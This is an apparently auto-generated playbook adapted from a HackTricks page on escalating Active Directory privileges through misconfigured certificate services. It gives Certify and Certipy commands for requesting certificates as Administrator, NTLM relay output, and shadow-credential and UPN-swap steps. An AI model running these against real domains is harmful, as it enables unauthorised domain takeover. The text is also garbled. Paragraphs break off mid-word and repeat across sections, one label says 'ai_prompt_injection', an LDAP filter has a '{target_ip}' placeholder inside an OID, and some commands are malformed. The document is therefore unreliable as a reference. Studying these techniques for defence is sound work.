# AD CS Domain Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A3F48DC475F28B8`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.local domain part: This modification does not violate constraints, given that Administrator@corp.local remains distinct as Administrator's userPrincipalName. Following this, the ESC9 certificate template, marked vulnerable, is requested as Jane: It's noted that the certificate's userPrincipalName reflects Administrator, devoid of any “object SID”. Jane's userPrincipalName is then reverted to her orig

## Concept

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.local domain part: This modification does not violate constraints, given that Administrator@corp.local remains distinct as Administrator's userPrincipalName. Following this, the ESC9 certificate template, marked vulnerable, is requested as Jane: It's noted that the certificate's userPrincipalName reflects Administrator, devoid of any “object SID”. Jane's userPrincipalName is then reverted to her orig

## Objective

Reproduce the documented solution for AD CS Domain Escalation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Explanation
- Abuse
- Abuse (command 2)
- Abuse (command 3)

## Tools

file, john, impacket, bloodhound

## Phases

### analysis: Explanation

The second abuse scenario is a variation of the first one: 1. Enrollment rights are granted to low-privileged users by the Enterprise CA. 2. The requirement for manager approval is disabled. 3. The need for authorized signatures is omitted. 4. An overly permissive security descriptor on the certificate template grants certificate enrollment rights to low-privileged users. 5. The certificate template is defined to include the Any Purpose EKU or no EKU. The Any Purpose EKU permits a certificate to

Documented artifact:
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage={target_ip}.0)(!(pkiextendedkeyusage=*))))

### analysis: Abuse

To verify whether the setting is activated, organizations can utilize the following command with certutil.exe: This operation essentially employs remote registry access, hence, an alternative approach might be: Tools like Certify and Certipy are capable of detecting this misconfiguration and exploiting it: To alter these settings, assuming one possesses domain administrative rights or equivalent, the following command can be executed from any workstation: To disable this configuration in your en

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

### analysis: Abuse (command 2)

To verify whether the setting is activated, organizations can utilize the following command with certutil.exe: This operation essentially employs remote registry access, hence, an alternative approach might be: Tools like Certify and Certipy are capable of detecting this misconfiguration and exploiting it: To alter these settings, assuming one possesses domain administrative rights or equivalent, the following command can be executed from any workstation: To disable this configuration in your en

```bash
reg.exe query \\\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

### analysis: Abuse (command 3)

To verify whether the setting is activated, organizations can utilize the following command with certutil.exe: This operation essentially employs remote registry access, hence, an alternative approach might be: Tools like Certify and Certipy are capable of detecting this misconfiguration and exploiting it: To alter these settings, assuming one possesses domain administrative rights or equivalent, the following command can be executed from any workstation: To disable this configuration in your en

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

### analysis: **Abuse**

Certify’s cas enumerates enabled HTTP AD CS endpoints: The msPKI-Enrollment-Servers property is used by enterprise Certificate Authorities (CAs) to store Certificate Enrollment Service (CES) endpoints. These endpoints can be parsed and listed by utilizing the tool Certutil.exe:

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

**Expected:** Certify.exe cas
...
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA

### analysis: Abuse with [Certipy](https://github.com/ly4k/Certipy)

The request for a certificate is made by Certipy by default based on the template Machine or User, determined by whether the account name being relayed ends in $. The specification of an alternative template can be achieved through the use of the -template parameter. A technique like PetitPotam can then be employed to coerce authentication. When dealing with domain controllers, the specification of -template DomainController is required.

**Expected:** certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...

### analysis: Abuse Scenario

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.loc

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

### analysis: Abuse Scenario (command 2)

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.loc

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

### analysis: Abuse Scenario (command 3)

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.loc

```bash
certipy req -username jane@corp.local -hashes  -ca corp-DC-CA -template ESC9
```

### analysis: Abuse Case 1

With StrongCertificateBindingEnforcement configured as 0, an account A with GenericWrite permissions can be exploited to compromise any account B. For instance, having GenericWrite permissions over Jane@corp.local, an attacker aims to compromise Administrator@corp.local. The procedure mirrors ESC9, allowing any certificate template to be utilized. Initially, Jane's hash is retrieved using Shadow Credentials, exploiting the GenericWrite. Subsequently, Jane's userPrincipalName is altered to Admini

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

### analysis: Abuse Case 1 (command 2)

With StrongCertificateBindingEnforcement configured as 0, an account A with GenericWrite permissions can be exploited to compromise any account B. For instance, having GenericWrite permissions over Jane@corp.local, an attacker aims to compromise Administrator@corp.local. The procedure mirrors ESC9, allowing any certificate template to be utilized. Initially, Jane's hash is retrieved using Shadow Credentials, exploiting the GenericWrite. Subsequently, Jane's userPrincipalName is altered to Admini

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

### analysis: Abuse Case 1 (command 3)

With StrongCertificateBindingEnforcement configured as 0, an account A with GenericWrite permissions can be exploited to compromise any account B. For instance, having GenericWrite permissions over Jane@corp.local, an attacker aims to compromise Administrator@corp.local. The procedure mirrors ESC9, allowing any certificate template to be utilized. Initially, Jane's hash is retrieved using Shadow Credentials, exploiting the GenericWrite. Subsequently, Jane's userPrincipalName is altered to Admini

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
